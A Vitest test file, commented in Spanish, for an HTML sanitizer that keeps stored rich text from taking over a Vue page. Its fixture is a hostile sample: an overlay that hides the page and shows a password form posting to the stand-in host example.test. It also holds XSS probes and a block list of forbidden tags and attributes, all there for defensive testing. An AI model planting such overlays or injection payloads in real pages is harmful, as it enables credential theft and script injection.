// @vitest-environment jsdom
import { describe, expect, it } from 'vitest'
import { sanitizeHtml } from '../sanitizeHtml'
import { HTML_CONTENT_CLASS, PAGE_FORBID_ATTR, PAGE_FORBID_TAGS } from '../htmlPagePolicy'

/**
 * El HTML guardado (un field Html o RichText) entra a la página con v-html. El script no es la única
 * forma de tomarla: un <style> ahí es global, un form postea a donde diga, un popover o una caja fija
 * tapan toda la pantalla. Viene de SchoolAid (199ee9f5).
 */
const parse = (html: string) => {
  const box = document.createElement('template')
  box.innerHTML = html
  return box.content
}

// Una firma que alguien guardó: cambia el estilo de la página, la tapa y pide una contraseña.
const SIGNATURE =
  '<p><strong>Ana</strong></p>' +
  '<style>body{visibility:hidden}</style>' +
  '<div style="position:fixed;inset:0;z-index:9999;background:#fff">' +
  '<form action="https://example.test/collect" method="post">' +
  '<input name="password" type="password"><button>Entrar</button></form></div>' +
  '<div popover="manual" id="pop">x</div><span popovertarget="pop">y</span>' +
  '<div style="position:sticky;top:0">z</div>' +
  '<div style="position:absolute;top:0;left:0">w</div>'

describe('la política de página', () => {
  // literal a propósito: quitar una entrada de la política tiene que fallar aquí
  it('prohíbe estas etiquetas y atributos', () => {
    expect([...PAGE_FORBID_TAGS].sort()).toEqual(['button', 'dialog', 'form', 'input', 'option', 'select', 'style', 'textarea'])
    expect([...PAGE_FORBID_ATTR].sort()).toEqual(['command', 'commandfor', 'for', 'popover', 'popovertarget'])
  })

  it('la contención del contenedor es contain: paint con scroll horizontal', () => {
    expect(HTML_CONTENT_CLASS).toContain('[contain:paint]')
    expect(HTML_CONTENT_CLASS).toContain('overflow-x-auto')
  })
})

describe('sanitizeHtml', () => {
  it('quita lo que toma la página y conserva el formato', () => {
    const out = parse(sanitizeHtml(SIGNATURE))

    expect(out.querySelector('strong')?.textContent).toBe('Ana')
    for (const tag of ['style', 'form', 'input', 'button']) expect(out.querySelector(tag)).toBeNull()
    expect(out.querySelector('[popover]')).toBeNull()
    expect(out.querySelector('[popovertarget]')).toBeNull()
    expect(sanitizeHtml(SIGNATURE)).not.toMatch(/position:\s*(fixed|sticky)/)
    // absolute sin una caja posicionada del mismo HTML también se va
    expect(sanitizeHtml(SIGNATURE)).not.toMatch(/position:\s*absolute/)
  })

  it('conserva el iframe absolute dentro de su marco relative (el embed de video del editor)', () => {
    const html = '<div style="position:relative;padding-top:56.25%"><p style="position:absolute;top:0">v</p></div>'
    const out = parse(sanitizeHtml(html))

    expect((out.querySelector('div') as HTMLElement).style.position).toBe('relative')
    expect((out.querySelector('p') as HTMLElement).style.position).toBe('absolute')
  })

  it('quita custom properties y un label con for', () => {
    const out = parse(sanitizeHtml('<p style="--x:1;color:red">a</p><label for="password">b</label>'))

    expect((out.querySelector('p') as HTMLElement).getAttribute('style')).not.toContain('--x')
    expect(out.querySelector('label')?.hasAttribute('for')).toBe(false)
  })

  it('sigue quitando script y handlers', () => {
    const out = sanitizeHtml('<img src="x" onerror="alert(1)"><script>alert(2)</script><a href="javascript:alert(3)">l</a>')

    expect(out).not.toContain('onerror')
    expect(out).not.toContain('<script')
    expect(out).not.toContain('javascript:')
  })
})

describe('todo v-html del paquete va contenido', () => {
  // El contenedor de cada v-html lleva HTML_CONTENT_CLASS en la misma etiqueta. El índice de Html y
  // RichText lo había perdido (2.1.2); SchoolAid lo comprueba igual en sus propias vistas.
  // Relativo a este archivo (`../../../` = `src/` del paquete): un glob con `/src/` buscaría en la app
  // (ver boundary.spec.ts).
  const sources = import.meta.glob('../../../**/*.vue', { query: '?raw', import: 'default', eager: true }) as Record<string, string>
  // La carita no cuenta: no es HTML guardado, es un dibujo fijo del paquete (`brand/face.mjs`).
  const DRAWING = 'brand/SaidFace.vue'
  const hosts = Object.entries(sources).filter(([path]) => !path.endsWith(DRAWING)).flatMap(([path, src]) => {
    const template = src.slice(src.indexOf('<template'))
    return Array.from(template.matchAll(/\sv-html="/g), (m) => {
      const tag = template.slice(template.lastIndexOf('<', m.index), m.index)
      return [path.replace(/^(\.\.\/)+/, ''), tag] as const
    })
  })

  it('encuentra los contenedores', () => {
    expect(hosts.length).toBeGreaterThanOrEqual(5)
  })

  it.each(hosts)('%s', (_path, tag) => {
    expect(tag).toContain(':class="HTML_CONTENT_CLASS"')
  })
})
